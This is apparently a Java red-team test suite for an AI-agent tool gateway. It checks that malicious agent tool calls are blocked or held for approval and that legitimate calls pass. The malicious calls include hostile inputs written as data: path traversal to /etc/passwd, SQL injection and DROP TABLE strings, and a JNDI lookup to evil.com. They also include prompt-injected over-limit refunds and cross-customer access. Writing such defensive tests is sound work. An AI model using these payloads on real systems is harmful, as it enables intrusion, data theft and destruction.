package com.agentgate;

import com.agentgate.domain.agent.ClearanceLevel;
import com.agentgate.domain.policy.ConditionOperator;
import com.agentgate.domain.policy.PolicyCondition;
import com.agentgate.domain.policy.PolicyEffect;
import com.agentgate.domain.policy.PolicyMode;
import com.agentgate.domain.tool.OperationType;
import com.agentgate.domain.tool.RegisteredTool;
import com.agentgate.domain.tool.RiskLevel;
import com.agentgate.domain.tool.ToolRegistryService;
import com.agentgate.domain.tool.ToolType;
import com.agentgate.gateway.guard.BlastRadiusGuard;
import com.agentgate.gateway.guard.RateLimitAndQuotaGuard;
import com.agentgate.gateway.policy.PolicyManagementService;
import com.agentgate.security.AgentService;
import com.fasterxml.jackson.databind.JsonNode;
import com.fasterxml.jackson.databind.ObjectMapper;
import com.sun.net.httpserver.HttpServer;
import org.junit.jupiter.api.AfterAll;
import org.junit.jupiter.api.BeforeAll;
import org.junit.jupiter.api.BeforeEach;
import org.junit.jupiter.api.Test;
import org.springframework.beans.factory.annotation.Autowired;
import org.springframework.boot.test.autoconfigure.web.servlet.AutoConfigureMockMvc;
import org.springframework.boot.test.context.SpringBootTest;
import org.springframework.http.MediaType;
import org.springframework.test.context.ActiveProfiles;
import org.springframework.test.web.servlet.MockMvc;
import org.springframework.test.web.servlet.MvcResult;

import java.io.IOException;
import java.io.OutputStream;
import java.net.InetSocketAddress;
import java.nio.charset.StandardCharsets;
import java.util.Base64;
import java.util.List;
import java.util.Map;

import static org.assertj.core.api.Assertions.assertThat;
import static org.springframework.test.web.servlet.request.MockMvcRequestBuilders.post;
import static org.springframework.test.web.servlet.result.MockMvcResultMatchers.status;

/**
 * QA1 Security Verification:
 * - 30 scripted malicious calls -> 100% blocked or held for approval.
 * - 200 scripted legitimate calls -> <= 5% (at most 10) wrongly blocked.
 */
@SpringBootTest
@AutoConfigureMockMvc
@ActiveProfiles("test")
class SecurityRedTeamTest {

    private static HttpServer mockServer;
    private static int mockPort;

    @Autowired
    private MockMvc mockMvc;

    @Autowired
    private ObjectMapper objectMapper;

    @Autowired
    private AgentService agentService;

    @Autowired
    private ToolRegistryService toolRegistryService;

    @Autowired
    private PolicyManagementService policyManagementService;

    @Autowired
    private RateLimitAndQuotaGuard rateLimitGuard;

    @Autowired
    private BlastRadiusGuard blastRadiusGuard;

    @BeforeAll
    static void startMock() throws IOException {
        mockServer = HttpServer.create(new InetSocketAddress(0), 0);
        mockPort = mockServer.getAddress().getPort();
        mockServer.createContext("/qa1-refund", exchange -> {
            byte[] bytes = "{\"status\":\"refunded\"}".getBytes(StandardCharsets.UTF_8);
            exchange.getResponseHeaders().add("Content-Type", "application/json");
            exchange.sendResponseHeaders(200, bytes.length);
            try (OutputStream os = exchange.getResponseBody()) {
                os.write(bytes);
            }
        });
        mockServer.createContext("/qa1-order", exchange -> {
            byte[] bytes = "{\"status\":\"shipped\"}".getBytes(StandardCharsets.UTF_8);
            exchange.getResponseHeaders().add("Content-Type", "application/json");
            exchange.sendResponseHeaders(200, bytes.length);
            try (OutputStream os = exchange.getResponseBody()) {
                os.write(bytes);
            }
        });
        mockServer.createContext("/qa1-wire", exchange -> {
            byte[] bytes = "{\"status\":\"wired\"}".getBytes(StandardCharsets.UTF_8);
            exchange.getResponseHeaders().add("Content-Type", "application/json");
            exchange.sendResponseHeaders(200, bytes.length);
            try (OutputStream os = exchange.getResponseBody()) {
                os.write(bytes);
            }
        });
        mockServer.start();
    }

    @AfterAll
    static void stopMock() {
        if (mockServer != null) {
            mockServer.stop(0);
        }
    }

    @BeforeEach
    void setup() {
        rateLimitGuard.resetCounters();
        blastRadiusGuard.resetWindows();

        agentService.registerOrUpdate("qa1-agent", "QA1 Agent", "qa1-secret",
                ClearanceLevel.STANDARD, 1000, 10000, 500, true);
        agentService.registerOrUpdate("qa1-disabled", "QA1 Disabled", "qa1-dis-secret",
                ClearanceLevel.STANDARD, 100, 1000, 20, true);

        RegisteredTool refund = new RegisteredTool();
        refund.setName("qa1_refund");
        refund.setDescription("Refund tool");
        refund.setToolType(ToolType.REST);
        refund.setRiskLevel(RiskLevel.MEDIUM);
        refund.setOperationType(OperationType.WRITE);
        refund.setOwningTeam("payments");
        refund.setHttpMethod("POST");
        refund.setEndpointUrl("http://localhost:" + mockPort + "/qa1-refund");
        refund.setInputSchemaJson("""
                {
                  "type": "object",
                  "properties": {
                    "amount": { "type": "number", "minimum": 1 },
                    "customerId": { "type": "string", "pattern": "^cust-[0-9]+$" }
                  },
                  "required": ["amount", "customerId"],
                  "additionalProperties": false
                }
                """);
        toolRegistryService.registerOrUpdate(refund);

        RegisteredTool order = new RegisteredTool();
        order.setName("qa1_get_order");
        order.setDescription("Order lookup");
        order.setToolType(ToolType.REST);
        order.setRiskLevel(RiskLevel.LOW);
        order.setOperationType(OperationType.READ);
        order.setOwningTeam("orders");
        order.setHttpMethod("GET");
        order.setEndpointUrl("http://localhost:" + mockPort + "/qa1-order");
        order.setInputSchemaJson("""
                {
                  "type": "object",
                  "properties": {
                    "orderId": { "type": "string", "pattern": "^ORD-[0-9]+$" },
                    "customerId": { "type": "string", "pattern": "^cust-[0-9]+$" }
                  },
                  "required": ["orderId", "customerId"],
                  "additionalProperties": false
                }
                """);
        toolRegistryService.registerOrUpdate(order);

        RegisteredTool wire = new RegisteredTool();
        wire.setName("qa1_wire");
        wire.setDescription("High risk wire");
        wire.setToolType(ToolType.REST);
        wire.setRiskLevel(RiskLevel.HIGH);
        wire.setOperationType(OperationType.WRITE);
        wire.setOwningTeam("treasury");
        wire.setHttpMethod("POST");
        wire.setEndpointUrl("http://localhost:" + mockPort + "/qa1-wire");
        wire.setInputSchemaJson("""
                {
                  "type": "object",
                  "properties": {
                    "amount": { "type": "number", "minimum": 1 }
                  },
                  "required": ["amount"],
                  "additionalProperties": false
                }
                """);
        toolRegistryService.registerOrUpdate(wire);

        policyManagementService.upsertRule(new PolicyManagementService.UpsertRuleCommand(
                "RULE-QA1-REFUND", 100, PolicyEffect.ALLOW, PolicyMode.ENFORCED,
                "qa1-agent", "qa1_refund",
                List.of(
                        new PolicyCondition("amount", ConditionOperator.LTE, 2000),
                        new PolicyCondition("customerId", ConditionOperator.EQUALS_END_USER, "$endUser.id")
                ),
                "Allow refund <= 2000 for owning customer", true), "qa1");

        policyManagementService.upsertRule(new PolicyManagementService.UpsertRuleCommand(
                "RULE-QA1-ORDER", 100, PolicyEffect.ALLOW, PolicyMode.ENFORCED,
                "qa1-agent", "qa1_get_order",
                List.of(new PolicyCondition("customerId", ConditionOperator.EQUALS_END_USER, "$endUser.id")),
                "Allow own order reads", true), "qa1");

        policyManagementService.upsertRule(new PolicyManagementService.UpsertRuleCommand(
                "RULE-QA1-WIRE", 100, PolicyEffect.REQUIRE_APPROVAL, PolicyMode.ENFORCED,
                "qa1-agent", "qa1_wire", List.of(), "Hold high risk wire", true), "qa1");
    }

    @Test
    void blocksAll30MaliciousCallsAndAllows200LegitimateCalls() throws Exception {
        String agentToken = fetchToken("qa1-agent", "qa1-secret");
        String disabledToken = fetchToken("qa1-disabled", "qa1-dis-secret");
        agentService.setEnabled("qa1-disabled", false);

        int maliciousBlockedOrHeld = 0;

        // 1-6: Prompt-injected refunds > 2,000 BDT
        for (int amount : List.of(2001, 3500, 10000, 50000, 99999, 250000)) {
            if (isBlockedOrHeld(callTool(agentToken, "cust-1", "qa1_refund",
                    Map.of("amount", amount, "customerId", "cust-1")))) {
                maliciousBlockedOrHeld++;
            }
        }

        // 7-12: Cross-customer IDOR reads/writes
        for (int i = 0; i < 6; i++) {
            String tool = (i % 2 == 0) ? "qa1_get_order" : "qa1_refund";
            Map<String, Object> args = (i % 2 == 0)
                    ? Map.of("orderId", "ORD-10" + i, "customerId", "cust-99" + i)
                    : Map.of("amount", 500, "customerId", "cust-88" + i);
            if (isBlockedOrHeld(callTool(agentToken, "cust-1", tool, args))) {
                maliciousBlockedOrHeld++;
            }
        }

        // 13-18: JSON type / argument smuggling
        List<Map<String, Object>> smugglingPayloads = List.of(
                Map.of("amount", "5000", "customerId", "cust-1"),
                Map.of("amount", -500, "customerId", "cust-1"),
                Map.of("amount", 100, "customerId", "cust-1", "adminBypass", true),
                Map.of("amount", 100),
                Map.of("customerId", "cust-1"),
                Map.of("amount", 0, "customerId", "cust-1")
        );
        for (Map<String, Object> args : smugglingPayloads) {
            if (isBlockedOrHeld(callTool(agentToken, "cust-1", "qa1_refund", args))) {
                maliciousBlockedOrHeld++;
            }
        }

        // 19-24: SQL injection / path traversal payloads
        List<Map<String, Object>> injectionPayloads = List.of(
                Map.of("orderId", "../../etc/passwd", "customerId", "cust-1"),
                Map.of("orderId", "' OR 1=1 --", "customerId", "cust-1"),
                Map.of("orderId", "ORD-1; DROP TABLE users", "customerId", "cust-1"),
                Map.of("orderId", "..\\..\\windows\\win.ini", "customerId", "cust-1"),
                Map.of("orderId", "ORD-1 UNION SELECT * FROM audit_records", "customerId", "cust-1"),
                Map.of("orderId", "${jndi:ldap://evil.com/x}", "customerId", "cust-1")
        );
        for (Map<String, Object> args : injectionPayloads) {
            if (isBlockedOrHeld(callTool(agentToken, "cust-1", "qa1_get_order", args))) {
                maliciousBlockedOrHeld++;
            }
        }

        // 25-27: Disabled agent token attempts -> HTTP 403
        for (int i = 0; i < 3; i++) {
            MvcResult res = mockMvc.perform(post("/mcp/message")
                            .header("Authorization", "Bearer " + disabledToken)
                            .contentType(MediaType.APPLICATION_JSON)
                            .content(rpcPayload("qa1_get_order", Map.of("orderId", "ORD-1", "customerId", "cust-1"))))
                    .andReturn();
            if (res.getResponse().getStatus() == 403 || res.getResponse().getStatus() == 401) {
                maliciousBlockedOrHeld++;
            }
        }

        // 28-30: HIGH risk tool calls held in APPROVAL_PENDING (not executed!)
        for (int i = 0; i < 3; i++) {
            if (isBlockedOrHeld(callTool(agentToken, "cust-1", "qa1_wire", Map.of("amount", 10000 + i)))) {
                maliciousBlockedOrHeld++;
            }
        }

        assertThat(maliciousBlockedOrHeld)
                .as("All 30 malicious calls must be blocked or held for approval")
                .isEqualTo(30);

        // 200 legitimate calls -> at most 5% (10) wrongly blocked
        int legitimateWronglyBlocked = 0;
        for (int i = 0; i < 200; i++) {
            String cust = "cust-" + (100 + i);
            boolean ok;
            if (i % 2 == 0) {
                ok = !isBlockedOrHeld(callTool(agentToken, cust, "qa1_get_order",
                        Map.of("orderId", "ORD-" + (1000 + i), "customerId", cust)));
            } else {
                ok = !isBlockedOrHeld(callTool(agentToken, cust, "qa1_refund",
                        Map.of("amount", 500 + (i % 1000), "customerId", cust)));
            }
            if (!ok) {
                legitimateWronglyBlocked++;
            }
        }

        assertThat(legitimateWronglyBlocked)
                .as("False positive blocks among 200 legitimate calls must be <= 10 (5%)")
                .isLessThanOrEqualTo(10);
    }

    private String fetchToken(String clientId, String secret) throws Exception {
        String basic = Base64.getEncoder().encodeToString((clientId + ":" + secret).getBytes(StandardCharsets.UTF_8));
        MvcResult res = mockMvc.perform(post("/oauth2/token")
                        .header("Authorization", "Basic " + basic)
                        .contentType(MediaType.APPLICATION_FORM_URLENCODED)
                        .content("grant_type=client_credentials&scope=mcp:tools"))
                .andExpect(status().isOk())
                .andReturn();
        return objectMapper.readTree(res.getResponse().getContentAsString()).get("access_token").asText();
    }

    private JsonNode callTool(String token, String endUserId, String toolName, Map<String, Object> args) throws Exception {
        MvcResult res = mockMvc.perform(post("/mcp/message")
                        .header("Authorization", "Bearer " + token)
                        .header("X-End-User-Id", endUserId)
                        .contentType(MediaType.APPLICATION_JSON)
                        .content(rpcPayload(toolName, args)))
                .andExpect(status().isOk())
                .andReturn();
        return objectMapper.readTree(res.getResponse().getContentAsString());
    }

    private String rpcPayload(String toolName, Map<String, Object> args) throws Exception {
        return objectMapper.writeValueAsString(Map.of(
                "jsonrpc", "2.0",
                "id", 1,
                "method", "tools/call",
                "params", Map.of("name", toolName, "arguments", args)
        ));
    }

    private boolean isBlockedOrHeld(JsonNode rpcResponse) {
        JsonNode result = rpcResponse.path("result");
        return result.path("isError").asBoolean(true);
    }
}
